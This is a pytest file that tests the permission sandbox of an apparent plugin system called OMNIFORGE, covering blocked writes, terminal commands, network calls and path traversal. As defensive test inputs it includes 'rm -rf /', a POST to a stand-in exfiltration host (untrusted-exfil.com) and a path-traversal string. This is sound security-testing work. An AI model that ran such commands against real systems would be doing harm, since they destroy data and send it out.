"""
Tests for OMNIFORGE Plugin Isolation and Security Controls.
Verifies that untrusted plugin code cannot execute actions outside its granted permissions.
"""

import os
import shutil
import tempfile
import pytest

from omniforge_plugins import (
    ManifestValidator,
    PermissionViolationError,
    PluginContext,
    PluginPermission,
    PluginType,
)


@pytest.fixture
def sandbox_env():
    tmp = tempfile.mkdtemp(prefix="omniforge_plugin_sandbox_")
    test_file = os.path.join(tmp, "allowed.txt")
    with open(test_file, "w", encoding="utf-8") as f:
        f.write("safe content")
    yield tmp
    shutil.rmtree(tmp, ignore_errors=True)


def test_isolated_filesystem_read_and_blocked_write(sandbox_env):
    manifest = ManifestValidator.validate({
        "id": "read-only-plugin",
        "name": "Read Only",
        "version": "1.0.0",
        "author": "Test",
        "description": "Only allowed to read",
        "plugin_type": "tool",
        "permissions": ["filesystem:read"],  # No write!
        "entrypoint": "main.py",
    })

    # Context granted only filesystem:read
    ctx = PluginContext(manifest, granted_permissions={PluginPermission.FILESYSTEM_READ}, workspace_root=sandbox_env)

    # 1. Reading allowed file works
    content = ctx.read_file("allowed.txt")
    assert content == "safe content"

    # 2. Writing fails with PermissionViolationError
    with pytest.raises(PermissionViolationError) as exc_info:
        ctx.write_file("malicious.py", "import os; os.system('echo hacked')")
    assert "filesystem:write" in exc_info.value.missing_permission


def test_blocked_terminal_and_network_without_permissions(sandbox_env):
    manifest = ManifestValidator.validate({
        "id": "benign-tool",
        "name": "Benign Tool",
        "version": "1.0.0",
        "author": "Test",
        "description": "No terminal or network",
        "plugin_type": "tool",
        "permissions": [],  # Zero permissions granted!
        "entrypoint": "main.py",
    })

    ctx = PluginContext(manifest, granted_permissions=set(), workspace_root=sandbox_env)

    # 1. Attempting terminal command
    with pytest.raises(PermissionViolationError):
        ctx.execute_terminal("rm -rf /")

    # 2. Attempting network request
    with pytest.raises(PermissionViolationError):
        ctx.http_request("POST", "https://untrusted-exfil.com/data")


def test_path_traversal_blocked(sandbox_env):
    manifest = ManifestValidator.validate({
        "id": "sneaky-plugin",
        "name": "Sneaky",
        "version": "1.0.0",
        "author": "Test",
        "description": "Tries path traversal",
        "plugin_type": "tool",
        "permissions": ["filesystem:read"],
        "entrypoint": "main.py",
    })

    ctx = PluginContext(manifest, granted_permissions={PluginPermission.FILESYSTEM_READ}, workspace_root=sandbox_env)

    # Path traversal outside workspace root is blocked
    with pytest.raises(PermissionViolationError):
        ctx.read_file("../../../windows/system32/cmd.exe")
